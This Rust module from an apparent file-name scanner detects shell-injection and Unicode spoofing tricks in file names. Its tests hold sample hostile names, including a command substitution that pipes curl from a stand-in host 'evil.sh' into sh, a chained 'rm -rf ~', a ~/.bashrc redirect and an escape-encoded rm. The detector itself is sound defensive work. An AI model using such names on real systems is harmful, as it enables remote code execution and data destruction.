//! Facts about a file name that rules look at: how a shell would read it, and
//! Unicode tricks that make a name look different from what it is.
//!
//! The rules themselves (which facts matter, how much, and why) live in the
//! `filia-names` ruleset of the FILia-detect repository. This module only
//! gathers facts, as signals and as extra `name` regions:
//!
//! * a `shell` region, `file name, read as shell commands`: one line per command bash would run,
//!   including commands inside `$(…)` and backticks, so rules can match the
//!   command words (`curl`, `rm`, …) and not just characters.
//! * a `name` region, `file name, normalised`: the name after Unicode compatibility mapping
//!   (NFKC, as Windows' best-fit conversion and many web backends do) with
//!   invisible characters removed, when that differs from the name.

use crate::analysis::{Analysis, RegionKind};
use brush_parser::ast;
use brush_parser::word::{WordPiece, WordPieceWithSource};
use unicode_normalization::UnicodeNormalization;
use unicode_security::MixedScript;

/// Most commands listed in the shell region; names are short, this only bounds
/// pathological input.
const MAX_COMMANDS: usize = 64;
/// Most nesting of `$(…)` followed.
const MAX_DEPTH: usize = 4;

/// Adds the name facts of `name` to `a`. `lossless` is false if the name was
/// not valid UTF-8 and `name` is a lossy copy.
pub fn check(a: &mut Analysis, name: &str, lossless: bool) {
    if !lossless {
        a.signal(
            "name:invalid-utf8",
            "the name is not valid UTF-8; programs show or convert it differently",
            None,
        );
    }
    shell(a, name);
    unicode(a, name);
}

// --- shell -------------------------------------------------------------------

#[derive(Default)]
struct Shell {
    commands: Vec<String>,
    substitutions: Vec<String>,
    expansions: Vec<String>,
    redirects: Vec<String>,
    chained: bool,
    piped: bool,
    background: bool,
    ansi_c: Vec<String>,
}

/// Characters without which bash reads a name as one plain word.
fn shell_relevant(name: &str) -> bool {
    name.contains(['$', '`', ';', '|', '&', '<', '>', '\n', '\r'])
}

fn shell(a: &mut Analysis, name: &str) {
    if !shell_relevant(name) {
        return;
    }
    let mut s = Shell::default();
    read_program(name, &mut s, 0);
    if !s.substitutions.is_empty() {
        a.signal(
            "name:shell-substitution",
            format!(
                "bash would run {} and put its output into the name",
                quoted(&s.substitutions)
            ),
            None,
        );
    }
    if s.chained {
        a.signal(
            "name:shell-chain",
            format!(
                "bash would split it into {} commands: {}",
                s.commands.len(),
                quoted(&s.commands)
            ),
            None,
        );
    }
    if s.piped {
        a.signal(
            "name:shell-pipe",
            format!(
                "bash would pipe one command into another: {}",
                quoted(&s.commands)
            ),
            None,
        );
    }
    if s.background && !s.chained && !s.piped {
        a.signal(
            "name:shell-background",
            format!(
                "bash would start {} as separate commands (`&`)",
                quoted(&s.commands)
            ),
            None,
        );
    }
    if !s.redirects.is_empty() {
        a.signal(
            "name:shell-redirect",
            format!(
                "bash would redirect input or output: {}",
                quoted(&s.redirects)
            ),
            None,
        );
    }
    if !s.expansions.is_empty() {
        a.signal(
            "name:shell-expansion",
            format!("bash would replace {}", quoted(&s.expansions)),
            None,
        );
    }
    if !s.ansi_c.is_empty() {
        a.signal(
            "name:shell-ansi-c",
            format!("$'…' text that bash decodes to {}", quoted(&s.ansi_c)),
            None,
        );
    }
    if !s.substitutions.is_empty() || s.chained || s.piped || s.background {
        let lines = s.commands.join("\n");
        a.region(
            RegionKind::Shell,
            "file name, read as shell commands",
            0,
            lines.into_bytes(),
        );
    }
}

fn quoted(v: &[String]) -> String {
    let shown: Vec<String> = v
        .iter()
        .take(6)
        .map(|c| format!("`{}`", crate::visible(c)))
        .collect();
    let more = if v.len() > 6 {
        format!(" and {} more", v.len() - 6)
    } else {
        String::new()
    };
    format!("{}{more}", shown.join(", "))
}

fn read_program(text: &str, s: &mut Shell, depth: usize) {
    if depth > MAX_DEPTH {
        return;
    }
    let opts = brush_parser::ParserOptions::default();
    let mut p = brush_parser::Parser::new(std::io::Cursor::new(text.as_bytes()), &opts);
    let Ok(prog) = p.parse_program() else {
        // unbalanced quotes and the like: still look at the words
        read_word(text, s, depth, &opts);
        return;
    };
    let mut items = 0;
    for list in &prog.complete_commands {
        for ast::CompoundListItem(and_or, sep) in &list.0 {
            items += 1;
            if matches!(sep, ast::SeparatorOperator::Async) {
                s.background = true;
            }
            if !and_or.additional.is_empty() {
                s.chained = true;
            }
            for pipeline in
                std::iter::once(&and_or.first).chain(and_or.additional.iter().map(|x| match x {
                    ast::AndOr::And(p) | ast::AndOr::Or(p) => p,
                }))
            {
                if pipeline.seq.len() > 1 {
                    s.piped = true;
                }
                for cmd in &pipeline.seq {
                    read_command(cmd, s, depth, &opts);
                }
            }
        }
    }
    // `a & b`: two items, the first in the background; that alone is common in
    // harmless names ("Tom & Jerry") and reported separately
    let sync_items = prog
        .complete_commands
        .iter()
        .flat_map(|l| l.0.iter())
        .filter(|ast::CompoundListItem(_, sep)| !matches!(sep, ast::SeparatorOperator::Async))
        .count();
    if items > 1 && (sync_items > 1 || text.contains(['\n', '\r', ';'])) {
        s.chained = true;
    }
}

fn read_command(
    cmd: &ast::Command,
    s: &mut Shell,
    depth: usize,
    opts: &brush_parser::ParserOptions,
) {
    if s.commands.len() < MAX_COMMANDS {
        s.commands.push(cmd.to_string().trim().to_string());
    }
    let ast::Command::Simple(sc) = cmd else {
        return;
    };
    let items = sc
        .prefix
        .iter()
        .flat_map(|p| p.0.iter())
        .chain(sc.suffix.iter().flat_map(|x| x.0.iter()));
    for item in items {
        match item {
            ast::CommandPrefixOrSuffixItem::IoRedirect(r) => {
                s.redirects.push(r.to_string().trim().to_string());
            }
            ast::CommandPrefixOrSuffixItem::Word(w) => read_word(&w.value, s, depth, opts),
            ast::CommandPrefixOrSuffixItem::AssignmentWord(_, w) => {
                read_word(&w.value, s, depth, opts)
            }
            ast::CommandPrefixOrSuffixItem::ProcessSubstitution(_, sub) => {
                let inner = sub.to_string();
                let inner = inner
                    .trim()
                    .trim_start_matches('(')
                    .trim_end_matches(')')
                    .trim()
                    .to_string();
                s.substitutions.push(inner.clone());
                read_program(&inner, s, depth + 1);
            }
        }
    }
    if let Some(w) = &sc.word_or_name {
        read_word(&w.value, s, depth, opts);
    }
}

fn read_word(word: &str, s: &mut Shell, depth: usize, opts: &brush_parser::ParserOptions) {
    if !word.contains(['$', '`']) {
        return;
    }
    if let Ok(pieces) = brush_parser::word::parse(word, opts) {
        read_pieces(word, &pieces, s, depth);
    }
}

fn read_pieces(word: &str, pieces: &[WordPieceWithSource], s: &mut Shell, depth: usize) {
    for p in pieces {
        match &p.piece {
            WordPiece::CommandSubstitution(inner)
            | WordPiece::BackquotedCommandSubstitution(inner) => {
                s.substitutions.push(inner.trim().to_string());
                read_program(inner, s, depth + 1);
            }
            WordPiece::DoubleQuotedSequence(v) | WordPiece::GettextDoubleQuotedSequence(v) => {
                read_pieces(word, v, s, depth)
            }
            WordPiece::ParameterExpansion(_) | WordPiece::ArithmeticExpression(_) => {
                s.expansions.push(
                    word.get(p.start_index..p.end_index)
                        .unwrap_or("$…")
                        .to_string(),
                );
            }
            WordPiece::AnsiCQuotedText(t) => {
                let decoded = ansi_c(t);
                if decoded != *t {
                    s.ansi_c.push(decoded);
                }
            }
            _ => {}
        }
    }
}

/// Decodes the escapes of bash's `$'…'` quoting (the common ones).
fn ansi_c(t: &str) -> String {
    let mut out = String::new();
    let mut it = t.chars().peekable();
    while let Some(c) = it.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        let Some(e) = it.next() else {
            out.push('\\');
            break;
        };
        let hex = |it: &mut std::iter::Peekable<std::str::Chars>, max: usize| {
            let mut v = String::new();
            while v.len() < max && it.peek().is_some_and(|c| c.is_ascii_hexdigit()) {
                v.push(it.next().unwrap_or('0'));
            }
            u32::from_str_radix(&v, 16).ok().and_then(char::from_u32)
        };
        match e {
            'n' => out.push('\n'),
            't' => out.push('\t'),
            'r' => out.push('\r'),
            'e' | 'E' => out.push('\x1b'),
            'x' => out.extend(hex(&mut it, 2)),
            'u' => out.extend(hex(&mut it, 4)),
            'U' => out.extend(hex(&mut it, 8)),
            '0'..='7' => {
                let mut v = String::from(e);
                while v.len() < 3 && it.peek().is_some_and(|c| ('0'..='7').contains(c)) {
                    v.push(it.next().unwrap_or('0'));
                }
                out.extend(u32::from_str_radix(&v, 8).ok().and_then(char::from_u32));
            }
            other => out.push(other),
        }
    }
    out
}

// --- Unicode -------------------------------------------------------------------

fn unicode(a: &mut Analysis, name: &str) {
    if name.is_ascii() {
        return;
    }
    // text hidden in Unicode tag characters (U+E0020..U+E007E map to ASCII)
    let hidden: String = name
        .chars()
        .filter_map(|c| match c as u32 {
            0xE0020..=0xE007E => char::from_u32(c as u32 - 0xE0000),
            _ => None,
        })
        .collect();
    if !hidden.is_empty() {
        a.signal(
            "name:hidden-text",
            format!(
                "invisible Unicode tag characters spell `{}`",
                crate::visible(&hidden)
            ),
            None,
        );
    }
    // a word that mixes alphabets: the classic look-alike trick (Cyrillic а in pаypal)
    let mixed: Vec<&str> = name
        .split(|c: char| !c.is_alphanumeric())
        .filter(|w| w.chars().count() >= 2 && !w.is_ascii() && !w.is_single_script())
        .collect();
    if !mixed.is_empty() {
        let shown: Vec<String> = mixed
            .iter()
            .take(4)
            .map(|w| format!("`{w}` (reads like `{}`)", skeleton(w)))
            .collect();
        a.signal(
            "name:mixed-script",
            format!("a word mixes alphabets: {}", shown.join(", ")),
            None,
        );
    }
    // the whole name looks like a plain ASCII name but is not one
    let sk = skeleton(name);
    let foreign_letters = name.chars().any(|c| !c.is_ascii() && c.is_alphanumeric());
    if foreign_letters && sk.is_ascii() && sk != name {
        a.signal(
            "name:confusable",
            format!(
                "looks like `{}` but uses other characters",
                crate::visible(&sk)
            ),
            None,
        );
    }
    // compatibility forms (fullwidth, ligatures, superscripts) and invisible
    // characters: what Windows' best-fit conversion and many backends turn the
    // name into
    let nfc: String = name.nfc().collect();
    let normal: String = name.nfkc().filter(|c| !is_invisible(*c)).collect();
    if normal != nfc {
        if name.nfkc().collect::<String>() != nfc {
            a.signal(
                "name:compat-form",
                format!(
                    "Unicode compatibility mapping (NFKC) turns it into `{}`",
                    crate::visible(&normal)
                ),
                None,
            );
        }
        a.region(
            RegionKind::Name,
            "file name, normalised",
            0,
            normal.into_bytes(),
        );
    }
}

fn skeleton(s: &str) -> String {
    unicode_security::skeleton(s).collect()
}

/// Characters that take no space or change how text is shown.
pub fn is_invisible(c: char) -> bool {
    matches!(c as u32,
        0x00AD | 0x034F | 0x061C | 0x115F | 0x1160 | 0x17B4 | 0x17B5 | 0x180B..=0x180F
        | 0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x206F | 0x3164 | 0xFE00..=0xFE0F
        | 0xFEFF | 0xFFA0 | 0xFFF9..=0xFFFB | 0x1BCA0..=0x1BCA3 | 0x1D173..=0x1D17A
        | 0xE0000..=0xE0FFF)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn facts(name: &str) -> Analysis {
        let mut a = Analysis::default();
        a.region(RegionKind::Name, "file name", 0, name.as_bytes().to_vec());
        check(&mut a, name, true);
        a
    }

    fn ids(name: &str) -> Vec<String> {
        facts(name).signals.into_iter().map(|s| s.id).collect()
    }

    #[test]
    fn substitution_shows_the_command() {
        let a = facts("$(curl -s evil.sh|sh).jpg");
        let s = a
            .signals
            .iter()
            .find(|s| s.id == "name:shell-substitution")
            .expect("substitution");
        assert!(s.detail.contains("curl -s evil.sh|sh"), "{}", s.detail);
        let region = a
            .regions
            .iter()
            .find(|r| r.location == "file name, read as shell commands")
            .expect("commands region");
        let text = String::from_utf8_lossy(&region.bytes);
        assert!(text.lines().any(|l| l.starts_with("curl")), "{text}");
        assert!(text.lines().any(|l| l.trim() == "sh"), "{text}");
    }

    #[test]
    fn backticks_and_chains() {
        assert!(ids("`id`.txt").contains(&"name:shell-substitution".to_string()));
        let v = ids("invoice;rm -rf ~;.pdf");
        assert!(v.contains(&"name:shell-chain".to_string()), "{v:?}");
        assert!(ids("a.jpg && reboot").contains(&"name:shell-chain".to_string()));
        assert!(ids("x | sh").contains(&"name:shell-pipe".to_string()));
        assert!(ids("a>~/.bashrc").contains(&"name:shell-redirect".to_string()));
        assert!(ids("cat${IFS}x").contains(&"name:shell-expansion".to_string()));
        let v = ids("$'\\x72\\x6d' -rf.jpg");
        assert!(v.contains(&"name:shell-ansi-c".to_string()), "{v:?}");
    }

    #[test]
    fn ampersand_alone_is_background_only() {
        let v = ids("Tom & Jerry.mp4");
        assert_eq!(v, vec!["name:shell-background".to_string()]);
    }

    #[test]
    fn plain_names_have_no_facts() {
        for n in [
            "IMG_20240101_123456.jpg",
            "holiday photo (2).jpg",
            "Müller Bericht.pdf",
            "Привет мир.jpg",
            "東京タワー.png",
            "résumé.pdf",
            "naïve café.txt",
            "Bob's photo.jpg",
            "Ελληνικά.doc",
        ] {
            assert!(ids(n).is_empty(), "{n}: {:?}", ids(n));
        }
    }

    #[test]
    fn unicode_tricks() {
        assert!(ids("pаypal.pdf").contains(&"name:mixed-script".to_string()));
        assert!(ids("pаypal.pdf").contains(&"name:confusable".to_string()));
        let a = facts("report\u{E0069}\u{E0067}\u{E006E}.txt");
        let s = a
            .signals
            .iter()
            .find(|s| s.id == "name:hidden-text")
            .unwrap();
        assert!(s.detail.contains("ign"), "{}", s.detail);
        let a = facts("x\u{FF02} --flag.txt");
        assert!(a.has_signal("name:compat-form"));
        assert!(
            a.regions
                .iter()
                .any(|r| r.location == "file name, normalised" && r.bytes.contains(&b'"'))
        );
    }

    #[test]
    fn ansi_c_decoding() {
        assert_eq!(ansi_c("\\x72\\x6d"), "rm");
        assert_eq!(ansi_c("\\101\\u0042"), "AB");
    }
}
